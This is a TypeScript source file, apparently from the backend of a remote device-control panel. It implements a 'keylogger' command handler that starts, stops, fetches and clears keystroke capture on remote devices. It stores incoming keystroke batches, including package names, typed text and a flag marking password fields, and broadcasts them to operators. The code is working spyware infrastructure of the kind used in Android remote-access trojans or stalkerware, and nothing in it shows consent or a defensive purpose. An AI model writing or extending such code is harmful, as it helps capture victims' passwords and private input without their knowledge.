import type { CommandHandler } from '../dispatcher.js';
import {
  clearKeystrokes,
  insertKeystrokes,
  type KeystrokeInput,
} from '../../../../modules/devices/keystroke-repository.js';
import { setState } from '../../../../modules/devices/client-repository.js';
import { addLog } from '../../../../shared/audit/index.js';
import { log } from '../../../../shared/logger/index.js';

interface KeystrokeEntry {
  package?: string;
  keyText?: string;
  isPassword?: boolean;
  eventType?: string;
  timestamp?: number;
  inputType?: number;
  viewId?: string;
}

function toInput(k: KeystrokeEntry): KeystrokeInput {
  return {
    packageName: k.package ?? '',
    keyText: k.keyText ?? '',
    isPassword: k.isPassword === true,
    eventType: k.eventType ?? '',
    ts: typeof k.timestamp === 'number' ? k.timestamp : 0,
    ...(k.inputType != null ? { inputType: k.inputType } : {}),
    ...(k.viewId != null ? { viewId: k.viewId } : {}),
  };
}

function persistStatus(deviceId: string, active: boolean, total: number, pending: number): void {
  setState(deviceId, 'keylogger_status', { active, total, pending });
}

export const keylogger: CommandHandler = {
  type: 'keylogger',
  async handle(req, _link, ctx) {
    const data = (req.data ?? {}) as Record<string, unknown>;
    const action = req.action;

    if (action === 'start' || action === 'stop' || action === 'status') {
      const active = data.active === true;
      const total = typeof data.total === 'number' ? data.total : 0;
      const pending = typeof data.pending === 'number' ? data.pending : 0;
      persistStatus(ctx.deviceId, active, total, pending);
      ctx.replyCommand(req.id ?? '', action === 'start' ? 'Started' : action === 'stop' ? 'Stopped' : 'Status');
      ctx.broadcastTyped('keylogger', action ?? 'status', { active, total, pending });
      return;
    }

    if (action === 'fetch') {
      const keystrokes = Array.isArray(data.keystrokes) ? (data.keystrokes as KeystrokeEntry[]) : [];
      const total = typeof data.total === 'number' ? data.total : keystrokes.length;
      const filtered = data.filtered === true;
      if (keystrokes.length > 0 && !filtered) {
        insertKeystrokes(ctx.deviceId, keystrokes.map(toInput));
      }
      ctx.replyCommand(req.id ?? '', `Fetched ${keystrokes.length}`);
      ctx.broadcastTyped('keylogger', 'fetch', { keystrokes, total, filtered });
      return;
    }

    if (action === 'clear') {
      clearKeystrokes(ctx.deviceId);
      ctx.replyCommand(req.id ?? '', 'Cleared');
      ctx.broadcastTyped('keylogger', 'clear', { cleared: true });
      return;
    }
  },
  async onEvent(env, _link, ctx) {
    if (env.action !== 'batch') return;
    const data = (env.data ?? {}) as Record<string, unknown>;
    const keystrokes = Array.isArray(data.keystrokes) ? (data.keystrokes as KeystrokeEntry[]) : [];
    if (keystrokes.length === 0) return;

    const inserted = insertKeystrokes(ctx.deviceId, keystrokes.map(toInput));

    addLog('DATA', 'KEYLOGGER', `Batch from ${ctx.deviceId} (${keystrokes.length} entries, ${inserted} stored)`);
    ctx.broadcastTyped('keylogger', 'batch', { keystrokes, acked: inserted });
    log.info(`Keylogger batch from ${ctx.deviceId}: ${keystrokes.length} entries, ${inserted} stored`);
  },
};
